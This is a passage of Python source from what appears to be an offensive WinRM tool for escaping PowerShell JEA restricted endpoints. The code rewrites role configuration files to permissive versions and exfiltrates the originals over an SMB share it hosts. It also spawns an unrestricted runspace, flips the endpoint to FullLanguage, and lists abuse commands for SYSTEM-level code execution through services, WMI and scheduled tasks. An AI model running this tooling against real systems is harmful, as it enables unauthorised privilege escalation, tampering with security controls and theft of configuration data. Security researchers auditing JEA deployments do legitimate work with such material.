        "Set-Content -LiteralPath $p -Value $c -Encoding UTF8 -Force;"
        "Set-PSSessionConfiguration -Name '" + safe_cfg + "' -Path $p -Force"
        "} } catch { } }"
    )


def _fulllanguage_restore_script(cfg: str) -> str:
    """The inverse of `_fulllanguage_flip_script`: if a `.dwrbak` exists for
    `cfg`'s .pssc, restore it and Set-PSSessionConfiguration -Force. Same `& { }`
    visibility bypass; best-effort, silent on failure (exit cleanup)."""
    safe_cfg = cfg.replace("'", "''")
    return (
        "& { try {"
        "$p = (Get-PSSessionConfiguration -Name '" + safe_cfg + "').ConfigFilePath;"
        "if ($p) {"
        "$bak = $p + '.dwrbak';"
        "if (Test-Path -LiteralPath $bak) {"
        "Copy-Item -LiteralPath $bak -Destination $p -Force;"
        "Set-PSSessionConfiguration -Name '" + safe_cfg + "' -Path $p -Force;"
        "Remove-Item -LiteralPath $bak -Force -ErrorAction SilentlyContinue"
        "} } } catch { } }"
    )


def _flip_and_reconnect(
    r_pool: RunspacePool, cfg: str, technique: str, shell: typing.Optional[str] = None,
    tries: int = 12, delay: float = 2.5,
) -> typing.Optional[RunspacePool]:
    """
    Fire `_fulllanguage_flip_script` via `technique`'s BLIND spawn -- a fresh
    child process outside the JEA proxy entirely, so this works from ANY
    technique (wmi/cim/newservice/.../externalcmd), regardless of what the
    current role visibility allows. Fire-and-forget on purpose: the flip
    restarts WinRM, which kills our own polling connection right along with it,
    so a capturing spawn can't reliably read the result back anyway -- success
    is verified the same way the rest of this tool verifies a config change:
    reconnect and check the resulting LanguageMode. Returns the fresh
    FullLanguage pool, or None (closing any pool that came back but wasn't
    actually FullLanguage -- caller keeps whatever it had).

    Retries the RECONNECT+LANGUAGEMODE-CHECK pair as a unit, not just the
    reconnect: WinRM can come back up and accept a new connection *before* the
    WSMan plugin has actually picked up the rewritten .pssc, so the first
    successful reconnect can still report the OLD LanguageMode. Treating that
    as a hard failure (checking the mode only once, after the retry loop had
    already returned) used to report "didn't take" even when the flip landed
    a few seconds later -- leaving the endpoint's config altered with no
    tracked cleanup, since the caller only registers a restore-on-exit after a
    *reported* success.
    """
    run_blind(r_pool, _fulllanguage_flip_script(cfg), technique, shell=shell)
    last = None
    for attempt in range(max(1, tries)):
        candidate = _open_fresh_pool(r_pool, cfg, tries=1)
        if candidate is not None:
            if detect_language_mode(candidate) == "FullLanguage":
                if last is not None:
                    try:
                        last.close()
                    except Exception:  # noqa: BLE001
                        pass
                return candidate
            if last is not None:
                try:
                    last.close()
                except Exception:  # noqa: BLE001
                    pass
            last = candidate
        if attempt + 1 < tries:
            time.sleep(delay)
    if last is not None:
        try:
            last.close()
        except Exception:  # noqa: BLE001
            pass
    return None


def _restore_fulllanguage(r_pool: RunspacePool, cfg: str) -> None:
    """Exit cleanup: put the endpoint's original LanguageMode back. Runs directly
    on r_pool via add_script -- valid because this is only ever called after a
    successful escalate, so r_pool IS FullLanguage already; the `& { }` wrapping
    in the script itself still resolves Get-/Set-PSSessionConfiguration even if
    the role never listed them in VisibleCmdlets. Restarts WinRM once more --
    fine, we're leaving. Best-effort, never raises."""
    try:
        ps = PowerShell(r_pool)
        ps.add_script(_fulllanguage_restore_script(cfg))
        ps.invoke()
    except Exception:  # noqa: BLE001
        pass


def _reconnect_and_verify(
    r_pool: RunspacePool, cfg: str
) -> typing.Optional[RunspacePool]:
    """Open a fresh session (re-reads the rewritten config) and confirm it's now
    escapable -- FullLanguage, or a shell/LOLBin exposed. Returns the fresh pool or
    None (closing it if the rewrite didn't take)."""
    ui.line("info", "Reconnecting to apply the new role on ", (cfg, "val.cfg"), "...")
    fresh = _open_fresh_pool(r_pool, cfg)
    if fresh is None:
        ui.err("Reconnect failed.")
        return None
    apps = _enum_names(fresh, "Get-Command", "Application")
    lm = detect_language_mode(fresh)
    if lm == "FullLanguage" or pick_external_shell(apps) or pick_lolbin(apps):
        where = "FullLanguage" if lm == "FullLanguage" else "cmd/powershell exposed"
        ui.line("ok", "Escaped -- role rewritten ({}). ".format(where),
                ("runjail", "val.cmd"), " / ", ("unrestrict", "val.cmd"), " now work.")
        return fresh
    ui.warn("Reconnected, but the endpoint still exposes no spawn primitive -- the role "
            "may be plugin-cached / a different .psrc backs it. Backups kept at *.dwrbak.")
    try:
        fresh.close()
    except Exception:  # noqa: BLE001
        pass
    return None


def run_unrestrict_conf(
    r_pool: RunspacePool, cfg: typing.Optional[str],
    source: typing.Optional[str] = None, target: typing.Optional[str] = None,
    host: typing.Optional[str] = None,
    user: typing.Optional[str] = None, password: typing.Optional[str] = None,
) -> typing.Optional[RunspacePool]:
    """
    AUTO universal escalation: rewrite the endpoint's own JEA config so a fresh
    session is escapable, then reconnect. Returns a NEW opened RunspacePool on
    success, else None. Backs up every file it overwrites to `<path>.dwrbak`.

    Full-auto (no source/target): discover the config (Get-PSSessionConfiguration ->
    .pssc -> role .psrc, else known defaults), stand up an OS-adaptive local SMB share
    (New-SmbShare on Windows / impacket on Linux), EXFIL each original file onto the
    share (which also confirms the path), rewrite the role .psrc permissive (expose
    cmd/powershell + '*' -- re-read live), Copy-Item them back over the originals, and
    reconnect. The reconnected role now exposes `externalcmd`, so the caller can flip
    the endpoint to FullLanguage the same technique-agnostic way `escalate` does for
    any other jailbreak technique (see `_flip_and_reconnect`).

    Overrides: `target` pins the role .psrc path; `source`+`target` is fully manual
    (your own share, no auto-host). If the auto share can't start (no admin / no
    impacket / target can't reach it) it degrades to a direct Set-Content write when
    that cmdlet is visible, else asks you to host the printed .psrc yourself.
    """
    cfg = cfg or "Microsoft.PowerShell"
    visible = set(_enum_names(r_pool, "Get-Command", "Cmdlet")) | \
        set(_enum_names(r_pool, "Get-Command", "Function"))
    can_write = bool(visible & {"Set-Content", "Out-File", "Add-Content"})

    # Fully manual: operator gave their own share source + the target path.
    if source and target:
        ui.line("warn", "Overwriting the role config (backup: ", (target + ".dwrbak", "val.path"), ")...")
        ok, err = _apply_config_overwrite(r_pool, target, source, "", can_write)
        if not ok:
            ui.err("Could not write {}: {}".format(target, err))
            return None
        ui.line("ok", "Role config rewritten.")
        fresh = _reconnect_and_verify(r_pool, cfg)
        if fresh is not None:
            _restore_configs(fresh, [target])
        return fresh

    # 1) discover the config path(s): explicit target -> Get-PSSessionConfiguration ->
    #    known defaults -> Copy-Item -WhatIf search (works with ONLY Copy-Item).
    ui.line("info", "Locating the role capability file (.psrc)...")
    disc = _discover_jea_config(r_pool, cfg)
    psrc_targets = [target] if target else list(disc["psrc"])
    if not psrc_targets:
        psrc_targets = _resolve_default_role_psrcs(r_pool)
    if not psrc_targets and not target:
        ui.line("info", "Enumeration locked down -- searching via Copy-Item -WhatIf "
                "(deep search, may take a moment)...")
        psrc_targets = _whatif_find_psrc(r_pool, cfg)
    if psrc_targets and not target:
        ui.line("ok", "Role config: ", (", ".join(psrc_targets), "val.path"), ".")
    if not psrc_targets:
        ui.err("Could not locate the role capability (.psrc) file here.")
        ui.hint("Pass it once you know it: unrestrict -m conf <target.psrc>")
        return None

    permissive = build_jailbreak_role_psrc()

    # DELIVERY route 1 (RELIABLE, sidesteps the target's guest-SMB block): write the
    # .psrc to a share OUR creds can write (authenticated), then Copy-Item its LOCAL
    # path over the role -- no reach-back, no guest session.
    local_src = _deliver_authed(r_pool, cfg, host, user, password, permissive)
    if local_src:
        overwritten = []
        for tgt in psrc_targets:
            ui.line("warn", "Overwriting the role config (backup: ", (tgt + ".dwrbak", "val.path"), ")...")
            ok, err = _apply_config_overwrite(r_pool, tgt, local_src, permissive, can_write)
            if ok:
                overwritten.append(tgt)
                ui.line("ok", "Role config rewritten.")
            else:
                ui.warn("Could not write {}: {}".format(tgt, err))
        if overwritten:
            fresh = _reconnect_and_verify(r_pool, cfg)
            if fresh is not None:
                # We're escalated -- put the on-disk role back (session stays escalated).
                _restore_configs(fresh, overwritten, local_src)
            return fresh
        ui.warn("Authenticated route couldn't overwrite the role -- trying a hosted share...")

    # 2) stand up the OS-adaptive local SMB share (degrade to Set-Content if it fails).
    share = None
    share_blocked = False
    try:
        share = _LocalPsrcShare(_operator_ip_for(host)).open()
        ui.line("info", "Hosting a local SMB share at ", (share.unc, "val.path"),
                " for the target to pull from.")
        # PRE-FLIGHT: confirm the target can actually read it (else the SMB session
        # is being refused -- guest/signing policy -- and we go straight to manual).
        ok, err = _share_selftest(r_pool, share)
        if not ok:
            ui.warn("The target can't read our share -- {}".format(
                (err or "SMB session refused").split(".")[0]))
            share.close()
            share = None
            share_blocked = True
    except Exception as e:  # noqa: BLE001
        ui.warn("Auto SMB share unavailable ({}).".format(e))
    if share is None:
        if not can_write:
            _manual_conf_hint(psrc_targets, share_blocked)
            return None
        ui.info("Falling back to a direct Set-Content write of the .psrc.")

    # 3) exfil -> modify -> back up -> overwrite each file.
    ui.warn("This OVERWRITES the endpoint's JEA role config (backed up to *.dwrbak).")
    wrote_any = False
    overwritten = []
    share_unreadable = False
    try:
        for tgt in psrc_targets:
            original = _exfil_via_share(r_pool, share, tgt) if share else ""
            permissive = _psrc_make_permissive(original)
            unc = share.put("evil_" + _rand_token()[:6] + ".psrc", permissive) if share else None
            ok, err = _apply_config_overwrite(r_pool, tgt, unc, permissive, can_write)
            if ok:
                wrote_any = True
                overwritten.append(tgt)
                ui.line("ok", "Rewrote role config ", (tgt, "val.path"), ".")
            else:
                ui.warn("Could not write {}: {}".format(tgt, err))
                if share is not None and _looks_unreadable(err):
                    share_unreadable = True
                    break  # the target can't read our share -> stop, go clean manual
    finally:
        if share:
            share.close()

    if wrote_any:
        fresh = _reconnect_and_verify(r_pool, cfg)
        if fresh is not None:
            _restore_configs(fresh, overwritten)
        return fresh
    # Nothing written. Discovery already found the target path, so fall back to a
    # CLEAN manual flow -- one command, path pre-filled.
    _manual_conf_hint(psrc_targets, share_blocked or share_unreadable)
    return None


def _looks_unreadable(err: str) -> str:
    """True-ish if a Copy-Item error means the target couldn't READ our share (guest/
    anonymous blocked) -- matched across EN + FR wording (path not found / denied)."""
    e = (err or "").lower()
    return any(k in e for k in (
        "cannot find path", "does not exist", "access is denied", "being used by",
        "n'existe pas", "introuvable", "accès refusé", "acces refuse",
        "chemin d'accès", "impossible de trouver"))


def _manual_conf_hint(psrc_targets: list, via_share: bool) -> None:
    """Clean manual fallback. The reliable delivery on a hardened target is NOT to
    make the target pull from us (its policy blocks unauthenticated guest SMB), but
    to write the .psrc to a share OUR account can write to (authenticated -> allowed),
    then have the JEA Copy-Item read it LOCALLY. Discovery already found the role path."""
    tgt = psrc_targets[0] if psrc_targets else "<role.psrc>"
    if via_share:
        ui.err("The target refused our share's SMB session -- it blocks UNAUTHENTICATED "
               "GUEST access (its own client policy, default on Server 2016+/Win10 1709+; "
               "not reachability/case -- those check out). Anonymous serving can't win here.")
    else:
        ui.err("Couldn't stage the .psrc automatically here.")
    ui.line("info", "Reliable route -- write it to a share YOUR account can write, then "
            "point Copy-Item at its LOCAL path on the target (no guest, no reach-back):")
    ui.line("info", "  1) from your box (authenticated as you): ",
            ("smbclient //<target>/<yourShare> -c 'put evil.psrc'", "val.cmd"))
    ui.line("info", "  2) ", ("unrestrict -m conf ", "val.cmd"),
            ("C:\\<localPathOfThatShare>\\evil.psrc", "val.path"), " ",
            ('"' + tgt + '"', "val.path"))
    ui.hint("Your JEA account often has a writable home share -> it lands at a local path "
            "like C:\\shares\\home\\<you>\\evil.psrc that the run-as reads locally.")
    _print_generated_psrc()


def _print_generated_psrc() -> None:
    """Show the permissive .psrc so the operator can host it on a share and pass it
    as <source> (the only path when a locked role hides all enumeration/write)."""
    ui.info("Host this permissive .psrc on a share and pass it as <source>:")
    print(build_jailbreak_role_psrc())


def ensure_unrestricted_runspace(r_pool: RunspacePool) -> bool:
    """
    Idempotently creates a brand-new, fully unrestricted nested Runspace
    living inside the same PowerShell process as the (possibly JEA-restricted)
    RunspacePool, and returns whether it came up as FullLanguage (i.e. usable).

    This is the classic JEA breakout: VisibleCmdlets/VisibleFunctions/
    LanguageMode restrictions are properties of the *InitialSessionState* the
    JEA endpoint's RunspacePool was built with -- a brand-new Runspace created
    via [runspacefactory]::CreateRunspace() gets PowerShell's *default*
    InitialSessionState instead, entirely bypassing the JEA role capability,
    with the same privileges as the session's run-as account. It only works
    if the *current* (restricted) session's LanguageMode is FullLanguage,
    since creating the runspace/PowerShell objects at all requires
    instantiating arbitrary .NET types.
    """
    script = (
        f"if (-not {_UNRESTRICTED_RUNSPACE_VAR}) {{"
        f"{_UNRESTRICTED_RUNSPACE_VAR} = [runspacefactory]::CreateRunspace();"
        f"{_UNRESTRICTED_RUNSPACE_VAR}.Open()"
        "};"
        f"{_UNRESTRICTED_RUNSPACE_VAR}.SessionStateProxy.LanguageMode"
    )
    try:
        ps = PowerShell(r_pool)
        ps.add_script(script)
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return False
    return not ps.had_errors and bool(ps.output) and str(ps.output[0]) == "FullLanguage"


def _obj_text(o: typing.Any) -> str:
    """
    Extract the string value of a PSRP output object.

    A plain string deserializes to `str`, but a *provider-decorated* string --
    e.g. a `Get-Content` line carrying PSPath/ReadCount note properties, which is
    exactly what a JEA session returns -- comes back as a GenericComplexObject
    whose `str()` is the literal `'None'`; its real text lives in the object's
    `<ToString>` value or, failing that, its adapted base value (`property_sets`).
    This reads whichever is present, so the temp-file capture reads (runjail via
    WMI/CIM/New-Service/Start-Process) work against REAL JEA endpoints, not just
    full sessions where Get-Content returns bare strings. Verified against a live
    ConstrainedLanguage/NoLanguage endpoint whose Get-Content stringified to
    'None' per line.
    """
    if o is None:
        return ""
    if isinstance(o, str):
        return o
    ts = getattr(o, "to_string", None)
    if ts is not None:
        return str(ts)
    props = getattr(o, "property_sets", None)
    if props:
        return "".join(_obj_text(x) for x in props)
    return str(o)


def _emit_line(line: typing.Any) -> None:
    """
    Prints one output line the way a normal (non-JEA) command does. A `[!] `
    prefix marks a nested/child error record, shown red -- mirroring how a full
    session surfaces its error stream after the output.
    """
    s = _obj_text(line)
    if s.startswith("[!] "):
        ui.err(s[4:])
    else:
        print(s)


def _run_and_stream(r_pool: RunspacePool, script: str) -> None:
    """
    Runs `script` -- which yields ready-to-print `Out-String -Stream` lines --
    in `r_pool` and streams each line as it arrives, exactly like the normal
    (non-JEA) execution path. This single display routine is what makes
    `unrestrict` and `runjail` output identical to a full session for ANY
    command, instead of each mode inventing its own (bug-prone) rendering.
    """
    ps = None
    try:
        ps = PowerShell(r_pool)
        ps.add_script(script)
        ps.begin_invoke()
        cursor = 0
        while ps.state == PSInvocationState.RUNNING:
            with DelayedKeyboardInterrupt():
                ps.poll_invoke()
            output = ps.output
            for line in output[cursor:]:
                _emit_line(line)
            cursor = len(output)
        for line in ps.output[cursor:]:  # drain any final lines
            _emit_line(line)
        if ps.streams.error:
            for error in ps.streams.error:
                ui.err(error._to_string)
                log.error("Error: {}".format(error._to_string))
    except KeyboardInterrupt:
        if ps is not None and ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()


def run_command_unrestricted(r_pool: RunspacePool, command: str) -> None:
    """
    Runs `command` inside the persistent unrestricted nested Runspace set up by
    ensure_unrestricted_runspace(), giving full cmdlet access regardless of what
    the JEA role capability exposes -- `cd`, variables, and functions loaded via
    `loadps` keep working across commands for the rest of the session.

    Output is rendered exactly like a normal session: the command is piped
    through `Out-String -Stream` inside the nested runspace (see
    build_unrestricted_wrapper_outstring) and the resulting lines are streamed
    to the terminal. This is the same cmdlet/pipeline a full session uses, so
    the result is identical for any command.
    """
    width = max(80, shutil.get_terminal_size((120, 30)).columns)
    wrapper = build_unrestricted_wrapper_outstring(command, width)
    _run_and_stream(r_pool, wrapper)


def get_unrestricted_location(r_pool: RunspacePool) -> typing.Optional[str]:
    """
    Resolves the current directory *inside the nested unrestricted runspace*,
    where `unrestrict`-mode commands (including `cd`) actually run. Querying the
    outer JEA pool's Get-Location instead would make the prompt lie after a
    `cd` while unrestricted. Returns None on any failure so get_prompt can fall
    back to the outer location.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_script(build_unrestricted_wrapper("(Get-Location).Path"))
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return None
    if ps.had_errors or not ps.output:
        return None
    return str(ps.output[0])


# --- JEA security knowledge base ------------------------------------------
# Commands/providers whose exposure undermines a JEA endpoint, per Microsoft's
# JEA "security considerations" doc
# (learn.microsoft.com/powershell/scripting/security/remoting/jea/security-considerations)
# plus standard offensive tradecraft. Each maps to (severity, why, how-to-abuse).
_SEVERITY_RANK = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}

# LanguageMode sets a technique is ACTUALLY exploitable in (used to downgrade a
# finding that the current mode blocks -- so a NoLanguage audit doesn't cry CRITICAL
# over Invoke-Expression/Add-Type/New-Object, which need the parser/FullLanguage).
_M_ALL = frozenset({"FullLanguage", "ConstrainedLanguage", "NoLanguage"})  # structured call
_M_PARSER = frozenset({"FullLanguage", "ConstrainedLanguage"})             # needs scriptblock/parser
_M_FULL = frozenset({"FullLanguage"})                                      # needs full expr/.NET

# Each maps to (severity, why, how-to-abuse, modes-it-works-in). Severity reflects
# what actually WORKS on CURRENT PowerShell -- historically-documented-but-mitigated
# vectors (Start-Job / *TypeData runspace tricks) are rated low, not high.
_JEA_DANGEROUS_CMDS = {
    # arbitrary code / process execution -- structured, so ALL modes
    "Start-Process": ("critical", "spawns an arbitrary program as the run-as account", "Start-Process powershell -ArgumentList '-c','<code>'", _M_ALL),
    "New-Service": ("critical", "a service BinaryPathName runs as SYSTEM on start -- privilege escalation, works in every LanguageMode", "New-Service -Name x -BinaryPathName 'cmd /c <cmd>'; Start-Service x (runjail -m newservice)", _M_ALL),
    "Set-Service": ("high", "repoint an existing service's binary then (re)start it -> code exec as that service", "Set-Service -Name svc ...; restart it", _M_ALL),
    "Register-ScheduledTask": ("critical", "task actions run as SYSTEM -- structured -Xml register works in every LanguageMode (privilege escalation)", "Register-ScheduledTask -Xml '<task/>' ...; Start-ScheduledTask (runjail -m scheduledtask)", _M_ALL),
    "Invoke-WmiMethod": ("critical", "Win32_Process Create spawns a FullLanguage child in ANY mode; Win32_Service Create runs as SYSTEM", "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList '<cmd>' (runjail -m wmi / -m wmiservice)", _M_ALL),
    "Invoke-CimMethod": ("critical", "Win32_Process Create via CIM (same escape as WMI) in ANY mode; Win32_Service Create runs as SYSTEM", "Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='<cmd>'} (runjail -m cim / -m cimservice)", _M_ALL),
    "Invoke-Item": ("high", "launches a file via its shell handler", "Invoke-Item <payload>", _M_ALL),
    # need the parser / FullLanguage -- downgraded automatically under NoLanguage
    "Invoke-Command": ("critical", "runs a scriptblock, incl. in a fresh runspace", "Invoke-Command -ScriptBlock { <code> }", _M_PARSER),
    "New-Object": ("high", "instantiates arbitrary .NET/COM types (member access needs the parser)", "New-Object -ComObject WScript.Shell -> .Run(...)", _M_PARSER),
    "Import-Module": ("high", "load an arbitrary module (code) if the path isn't capped", "Import-Module \\\\share\\evil.psm1", _M_PARSER),
    "Add-PSSnapin": ("medium", "load a snap-in (code)", "Add-PSSnapin <name>", _M_PARSER),
    "Invoke-Expression": ("critical", "runs an arbitrary string as PowerShell -- but IN the session's LanguageMode, so only useful in FullLanguage", "Invoke-Expression '<code>'", _M_FULL),
    "Add-Type": ("critical", "compiles & runs arbitrary C#", "Add-Type '<C# with Main/DllImport>'", _M_FULL),
    # historically-documented but MITIGATED on modern PowerShell -> low, not high
    "Start-Job": ("low", "jobs once ran in a NEW unrestricted runspace (MS) -- modern PowerShell BLOCKS this ('incompatible language mode'); use a spawn primitive instead", "unreliable on current PowerShell", _M_PARSER),
    "Register-ScheduledJob": ("low", "scheduled jobs once ran unrestricted (MS) -- same modern-PS block as Start-Job", "unreliable on current PowerShell", _M_PARSER),
    "Update-TypeData": ("low", "ScriptProperty injection ran in FullLanguage on OLD PS (MS) -- modern PS taints the scriptblock so it stays constrained", "unreliable on current PowerShell", _M_FULL),
    "Update-FormatData": ("low", "ScriptBlock via format.ps1xml on OLD PS (MS) -- same scriptblock-taint block as Update-TypeData", "unreliable on current PowerShell", _M_FULL),
    "Remove-TypeData": ("info", "part of the (mitigated) TypeData tampering chain", "-", _M_FULL),
    "Trace-Command": ("medium", "runs the traced -Expression scriptblock (MS)", "Trace-Command -Expression { <cmd> } ...", _M_PARSER),
    "Import-PSSession": ("low", "proxy commands in from another (unconstrained) session -- needs one to exist", "-", _M_PARSER),
    # file WRITE / registry WRITE -> handled as consolidated privilege-aware findings
    # (see audit_jea); kept here only for the 'dangerous' highlight + alias mapping.
    "Set-Content": ("high", "write files", "-", _M_ALL),
    "Add-Content": ("high", "write files", "-", _M_ALL),
    "Out-File": ("high", "write files", "-", _M_ALL),
    "New-Item": ("high", "create files/dirs", "-", _M_ALL),
    "Copy-Item": ("high", "copy files", "-", _M_ALL),
    "Move-Item": ("high", "move files", "-", _M_ALL),
    "Set-ItemProperty": ("high", "write registry", "-", _M_ALL),
    "New-ItemProperty": ("high", "write registry", "-", _M_ALL),
    # file READ -> role/config/secret disclosure (loot, not an escape)
    "Get-Content": ("low", "read arbitrary files -- .psrc/.pssc role files, configs, secrets", "Get-Content <path\\role.psrc>", _M_ALL),
    "Get-Credential": ("low", "prompt for / capture credentials", "-", _M_ALL),
}

# File-write cmdlets. As an admin/SYSTEM run-as, arbitrary file write is a top-tier
# escalation -- NOT just "drop a payload": DLL search-order hijack of a privileged
# service, replacing a service/scheduled-task binary, or Startup-folder persistence
# -> code exec as that service (often SYSTEM) on the next start/reboot. The same
# primitive also READS protected files (copy them somewhere readable to exfil).
# Surfaced as ONE privilege-aware finding (see audit_jea), not per-cmdlet noise.
_FILE_WRITE_CMDS = {"Set-Content", "Add-Content", "Out-File", "New-Item",
                    "Copy-Item", "Move-Item"}
# Registry-write cmdlets (Run keys / service ImagePath) -- escalation + persistence.
_REG_WRITE_CMDS = {"Set-ItemProperty", "New-ItemProperty"}

# Common built-in aliases for the above, so a visible alias is flagged too.
_DANGEROUS_ALIASES = {
    "iex": "Invoke-Expression", "icm": "Invoke-Command", "ii": "Invoke-Item",
    "saps": "Start-Process", "start": "Start-Process", "sajb": "Start-Job",
    "ipmo": "Import-Module", "sc": "Set-Content", "ac": "Add-Content",
    "ni": "New-Item", "cpi": "Copy-Item", "copy": "Copy-Item",
    "gc": "Get-Content", "cat": "Get-Content", "type": "Get-Content",
    "sp": "Set-ItemProperty",
}

# Code-exec cmdlets used to pick a runjail bypass when NOT FullLanguage.
_BYPASS_CODE_EXEC = (
    "Start-Job", "Start-Process", "Invoke-Command", "Invoke-Expression",
    "New-Service", "Add-Type", "Register-ScheduledTask",
)


def _probe_str(r_pool: RunspacePool, script: str) -> typing.Optional[str]:
    """
    Runs a one-liner and returns its first output as a string, or None.

    Uses add_script, which a NoLanguage endpoint rejects outright -- so this
    swallows *any* exception (not just transport faults) and returns None,
    letting the audit degrade gracefully instead of aborting on a hardened role.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_script(script)
        ps.invoke()
    except Exception:
        return None
    if ps.had_errors or not ps.output:
        return None
    return str(ps.output[0])


def _probe_app(r_pool: RunspacePool, exe: str) -> typing.Optional[str]:
    """
    Runs a visible external command (structured add_cmdlet, so it survives
    NoLanguage where add_script can't) and returns its first output line, or
    None. Used as a fallback to resolve identity via whoami when the .NET
    WindowsIdentity probe is blocked by the LanguageMode.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet(exe)
        ps.invoke()
    except Exception:
        return None
    if ps.had_errors or not ps.output:
        return None
    return str(ps.output[0]).strip()


def _enum_names(
    r_pool: RunspacePool, cmdlet: str, ctype: typing.Optional[str] = None
) -> list:
    """
    Enumerates command/alias/provider NAMES via a bare cmdlet call
    (Get-Command/Get-Alias/Get-PSProvider), reading each name CLIENT-SIDE from
    the returned object's string form.

    We deliberately do NOT pipe to `Select-Object -ExpandProperty Name`: a JEA
    RestrictedRemoteServer ships a *restricted* Select-Object proxy that drops
    the -ExpandProperty parameter, so that pipeline fails ("A parameter cannot be
    found that matches parameter name 'ExpandProperty'") on exactly the
    constrained endpoints we most need to enumerate. A CommandInfo/AliasInfo/
    ProviderInfo stringifies to its Name, so reading str(obj) is both simpler and
    survives NoLanguage. Returns [] if the probe itself is blocked.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet(cmdlet)
        if ctype:
            ps.add_parameter("CommandType", ctype)
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return []
    if ps.had_errors:
        return []
    names = set()
    for o in ps.output:
        n = str(o).strip()
        # Some AliasInfo objects stringify as "alias -> target"; keep the alias.
        if " -> " in n:
            n = n.split(" -> ", 1)[0].strip()
        if n:
            names.add(n)
    return sorted(names)


def _enum_app_paths(r_pool: RunspacePool) -> dict:
    """
    Maps each VisibleExternalCommand's basename(lower) -> its full on-disk path,
    read CLIENT-SIDE from the ApplicationInfo object's Definition/Source/Path
    (a JEA endpoint returns these as decorated objects). Used by 'copyitem' to
    find a WRITABLE allowed exe to overwrite. Note: Get-Command only lists PATH-
    resolvable apps, so a whitelisted exe outside PATH won't appear here.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet("Get-Command").add_parameter("CommandType", "Application")
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return {}
    if ps.had_errors:
        return {}
    out = {}
    for o in ps.output:
        name = _obj_text(o).strip()
        path = ""
        for attr in ("adapted_properties", "extended_properties"):
            props = getattr(o, attr, None)
            if not props:
                continue
            for key in ("Definition", "Source", "Path"):
                if key in props and props[key] is not None:
                    path = _obj_text(props[key]).strip()
                    if path:
                        break
            if path:
                break
        if name:
            out[name.lower()] = path or name
    return out


def _enum_aliases(r_pool: RunspacePool) -> list:
    """
    Enumerates visible aliases RESOLVED to their target command, as
    [(alias, target)] sorted by alias. Reads the AliasInfo's Definition
    client-side (a JEA endpoint's Get-Alias returns objects whose Definition
    property holds the resolved cmdlet). Used so an alias pointing at a
    dangerous/escape cmdlet is caught even when the cmdlet isn't visible by
    name. Returns [] if the probe is blocked.
    """
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet("Get-Alias")
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return []
    if ps.had_errors:
        return []
    out = {}
    for o in ps.output:
        name = _obj_text(o).strip()
        target = ""
        for attr in ("adapted_properties", "extended_properties"):
            props = getattr(o, attr, None)
            if not props:
                continue
            for key in ("Definition", "ResolvedCommandName", "ResolvedCommand",
                        "ReferencedCommand"):
                if key in props and props[key] is not None:
                    target = _obj_text(props[key]).strip()
                    if target:
                        break
            if target:
                break
        # Fallback: an AliasInfo may stringify as "alias -> target".
        if not target and " -> " in name:
            name, target = [x.strip() for x in name.split(" -> ", 1)]
        if name:
            out[name] = target
    return sorted(out.items())


def available_bypasses(
    language_mode: typing.Optional[str], visible: set, applications=frozenset()
) -> list:
    """
    JEA escape techniques usable given the session's LanguageMode, visible
    commands and visible external commands, best-first, as (key, description) --
    driven by the technique registry so it stays in sync with what runjail/
    runblind can actually do.
    """
    out = []
    if language_mode == "FullLanguage":
        out.append(("runspace", "runspacefactory breakout (persistent) -- 'unrestrict'"))
    for t in list_techniques(language_mode, visible, applications):
        if t.get("unrestrict_only"):
            verb = "unrestrict -m {} (persistent)".format(t["name"])
        elif t["captures"]:
            verb = "runjail (captures)"
        else:
            verb = "runblind (no output)"
        out.append((t["name"], "{} -- {}".format(t["desc"], verb)))
    return out


# The built-in session configurations a JEA deployment commonly forgets to remove.
# Reaching one of these bypasses a JEA lockdown that only restricts a NAMED endpoint.
_DEFAULT_ENDPOINTS = ("microsoft.powershell", "microsoft.powershell32",
                      "microsoft.powershell.workflow")


def _probe_default_endpoints(
    r_pool: RunspacePool, current_config: typing.Optional[str]
) -> list:
    """
    Actually TEST whether the built-in default session configurations are reachable
    from this connection (they're frequently left registered and UNrestricted -- a
    full bypass of a JEA lockdown that only constrains a named endpoint). Opens a
    fresh RunspacePool on the SAME transport for each default config and, if it
    connects, records its LanguageMode + whether we're admin there -- so the audit
    reports a CONFIRMED bypass (or a confirmed negative) instead of a guess.

    Best-effort: a config that refuses the connection (not registered / access
    denied) is marked not-reachable and never raises. NOTE the operator caveat:
    you may be allowed onto a default endpoint but WITHOUT admin, while the JEA
    run-as here IS admin -- so is_admin is captured to flag that privilege trade.
    """
    cur = (current_config or "microsoft.powershell").lower()
    conn = getattr(r_pool, "connection", None)
    results = []
    if conn is None:
        return results
    for cfg in _DEFAULT_ENDPOINTS:
        if cfg == cur:
            continue
        entry = {"config": cfg, "reachable": False, "language_mode": None,
                 "is_admin": None, "identity": None}
        rp2 = None
        try:
            rp2 = RunspacePool(conn, configuration_name=cfg)
            rp2.open()
            entry["reachable"] = True
            entry["language_mode"] = detect_language_mode(rp2)
            entry["identity"] = _probe_str(
                rp2, "[System.Security.Principal.WindowsIdentity]::GetCurrent().Name")
            adm = _probe_str(
                rp2,
                "([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]"
                "::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)")
            entry["is_admin"] = (adm or "").strip().lower() == "true"
        except Exception as e:  # noqa: BLE001 -- any connect/probe failure = not reachable
            log.info("default-endpoint probe %s: %r", cfg, e)
        finally:
            if rp2 is not None:
                try:
                    rp2.close()
                except Exception:  # noqa: BLE001
                    pass
        results.append(entry)
    return results


def _confirm_admin_via_write(r_pool: RunspacePool) -> typing.Optional[bool]:
    """
    Behaviourally CONFIRM the run-as is an admin/SYSTEM when identity/IsInRole probes
    are blocked (a locked NoLanguage role) but a write cmdlet is exposed: only an
